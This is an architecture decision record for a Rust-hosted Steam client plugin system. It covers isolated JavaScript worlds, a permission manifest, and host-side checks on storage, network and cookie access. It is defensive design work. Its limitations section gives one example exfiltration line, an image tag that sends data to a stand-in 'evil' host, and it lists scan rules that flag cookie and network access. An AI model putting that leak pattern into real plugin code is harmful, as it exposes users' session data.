# ADR-0003: Plugins are sandboxed JavaScript, with host capabilities supplied by Rust

* Status: **Accepted**
* Date: 2026-11-28
* Scope: `crates/stellar-runtime`, the JS SDK, the permission model

This is the central architecture decision of the project. It fixes where plugin code
runs, what it can reach, and what "written in Rust" means for Stellar.

## Question

Do plugins run as **pure injected JavaScript**, which is simplest but leaves Rust as only
the host and loader? Or do some plugins need a **native Rust-side component** with its own
IPC to the injected JS, which gives more power at the cost of more complexity?

## Options

### A. Pure injected JS (Rust is only the loader)

The plugin's JS runs in the page. Stellar finds it, injects it and re-injects it on reload.

| + | − |
|---|---|
| Smallest surface. Authors need only JS | No persistence except the page's own `localStorage`, which is *Steam's* origin storage, shared with Steam and every other plugin |
| No IPC, no native code | No way to enforce declared permissions: code in the main world can read cookies and call `SteamClient` |
| | No cross-window coordination, settings or logs |

### B. Native plugin components (Rust or other native code per plugin, plus IPC)

Each plugin can ship a backend: a dylib, a WASM module or a subprocess. It talks to its
injected JS over IPC.

| + | − |
|---|---|
| Unlimited power: files, network, OS APIs, heavy computation | **dylib**: arbitrary native code inside Stellar's process. There's no sandbox, an ABI-instability crash takes the host down, and every plugin becomes a binary-trust decision |
| | **WASM** (wasmtime): sandboxed, but more than 100 extra crates, and plugin authors need a WASM toolchain |
| | **subprocess**: OS isolation, but we would own an IPC protocol, lifecycle management, per-OS packaging and code signing |
| | Most real UI customisation needs none of this. The power mostly enlarges the attack surface beside a logged-in Steam session |

### C. Sandboxed JS plugins, with a fixed set of capabilities provided by the Rust host

Plugins remain JS-only. Each one runs in **its own isolated world**: the same DOM as Steam,
but separate JS globals, so it can't see Steam's internals or other plugins. The Rust host
provides a **small, fixed, permission-checked capability set** (persistent storage, logging,
lifecycle events) through a private per-plugin channel. No third-party native code runs.

| + | − |
|---|---|
| Rust is the trust boundary: it holds the storage, checks every host call against the manifest, and routes Steam lifecycle events | Plugins can't do what the host doesn't offer (no filesystem, no OS APIs) |
| Isolation is real for JS globals: Steam's `SteamClient`, its React internals and other plugins are invisible | Isolated worlds share the DOM, so they aren't a security boundary against a hostile plugin that has DOM access |
| One SDK, one review surface, no binaries to trust | Each new capability needs host code (deliberately) |
| Leaves room for native backends later: they would be one more capability provider behind the same RPC | |

## Decision

**Option C.**

The deciding factors:

1. **Safety near a logged-in session.** Option B would turn every plugin into "run this
   native binary with my user's privileges" in a process that can steer Steam's UI.
   Option C runs no third-party native code at all.
2. **It makes Rust matter.** Option A reduces Rust to a file copier. In option C the Rust
   host enforces permissions, owns persistence and drives lifecycles, and plugins cannot
   bypass any of it from JS.
3. **It's reversible.** If a real need for native backends appears, the host RPC already
   has the right shape: a sidecar process would register as a capability provider for
   specific plugins. Nothing in the SDK or the manifest has to change.

## Design

```
 page (Steam window)                                   Stellar host (Rust)
 ┌───────────────────────────────────────────┐        ┌────────────────────────────┐
 │ main world: Steam's own JS (untouched)     │        │ Supervisor (stellar-core)  │
 │───────────────────────────────────────────│  CDP   │                            │
 │ world "stellar"        style management    │◀──────▶│ Runtime host               │
 │ world "stellar:plugin:clock"               │        │  • compiles plugin sets    │
 │   SDK prelude → guards → plugin code       │ binding│  • RPC: storage / log      │
 │   __stellar_<token>(json) ─────────────────┼───────▶│    checked vs. manifest    │
 │   ◀── __stellarDispatch(event) ────────────┼────────│  • lifecycle dispatch      │
 └───────────────────────────────────────────┘        └────────────────────────────┘
```

* **One isolated world per plugin**, named `stellar:plugin:<id>`. Chromium keys worlds by
  name, so the document-start registration, current-document evaluation and later
  dispatches all reach the same world. We verified this against Chromium 158.
* **A private channel per plugin.** `Runtime.addBinding` registers
  `__stellar_<random-token>` with `executionContextName` set to the plugin's world. We
  verified it is visible **only** in that world: not in Steam's main world and not in other
  plugins' worlds. Bindings only install while the Runtime domain is enabled, so Stellar
  enables it only on pages that run plugins. The token is random per host run, and the
  host derives the caller's identity from the binding *name*, never from the payload.
* **Lifecycle events** come from the host. CDP navigation events (`frameNavigated`,
  `navigatedWithinDocument`) and target title changes are classified with a route table
  and dispatched into each plugin world as `navigate`, `library`, `game-page` and
  `unload`. The SDK also watches the Navigation API, deduplicates by URL, and fires an
  initial event at DOM ready, so plugins behave the same whether they loaded before or
  after the page.

### JS SDK (per plugin, injected before the plugin's code)

```js
stellar.id, stellar.version, stellar.permissions, stellar.page  // {kind, title, url}
stellar.onLibraryLoad(cb)              // the library route is shown
stellar.onGamePageLoad(cb)             // cb({ appId, url }) for a game's library page
stellar.onNavigate(cb)                 // cb({ url, previous })
stellar.onUnload(cb)                   // plugin disabled/updated/Stellar stopping: clean up DOM here
stellar.storage.get/set/remove/keys()  // host-backed, per-plugin, needs "storage"
stellar.log.info/warn/error()          // to Stellar's log
```

Plugin code runs as `(function (stellar) { … })(sdk)` inside a `try`. A failing plugin
can't break others. On update the SDK first unloads the previous instance, which runs its
`onUnload` callbacks and removes every listener the SDK registered.

### Permission model

| Permission | Risk | What happens if **not** declared |
|---|---|---|
| `dom-read` | normal | Disclosure only. Reading the DOM can't be blocked meaningfully in-page |
| `dom-write` | normal | Best-effort guard: common mutators (`appendChild`, `insertBefore`, `replaceChildren`, `remove`, `innerHTML`/`outerHTML`/`textContent` setters, `setAttribute`, `insertAdjacent*`, `append`/`prepend`) throw in the plugin's world |
| `storage` | normal | `stellar.storage` rejects. The **host also refuses** the RPC |
| `library` | normal | `stellar.steam` rejects. The **host also refuses** the RPC. Read-only: games, sizes, playtime, achievement progress, a drive and a folder *name* from Steam's own files, and purchase dates from its library window (one fixed script that only reads), never full paths, account names or SteamIDs |
| `network` | elevated | `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource` and `sendBeacon` throw in the plugin's world. `stellar.net.get` (an HTTPS GET the host makes: public hosts only, no cookies) is refused by the host |
| `cookies` | **sensitive** | `document.cookie` throws in the plugin's world |
| `main-world` | **sensitive** | The plugin runs isolated, which is the default |

The rules that apply to everyone:

* **Sensitive permissions are never silently allowed.** A plugin that declares `cookies`
  or `main-world` is *not loaded* until the user runs
  `stellar grant <plugin> <permission>`. Until then it shows as **blocked**, with the
  reason, in `stellar list` and the panel.
* **Page web storage is never available to plugins.** `localStorage`, `sessionStorage` and
  `indexedDB` in plugin worlds throw regardless of permissions, because they are Steam's
  origin storage. Plugins use `stellar.storage`.
* **A static scan** of each plugin's JS flags uses of `document.cookie`, network APIs,
  web storage, `SteamClient`, `eval` and `new Function`, and compares them with the
  declared permissions. Mismatches appear in `stellar inspect` before anything is enabled.
* **Never on remote pages.** Plugin sets carry `NotKinds([web])`, so they can't run on the
  store or community even through a `url:` target. The overlay is unreachable for all
  content.

### What this does *not* protect against (stated plainly)

Isolated worlds separate *JavaScript*, not the *DOM*. A plugin allowed to write the DOM
can, for example, add an `<img src="https://evil/?data">` and leak whatever it can read.
The guards stop the obvious channels and make honest plugins' needs explicit. **They are
not a sandbox for a malicious plugin.** The real protection is the manifest disclosure
plus the user's decision to install. `stellar inspect` exists to make that decision
informed.
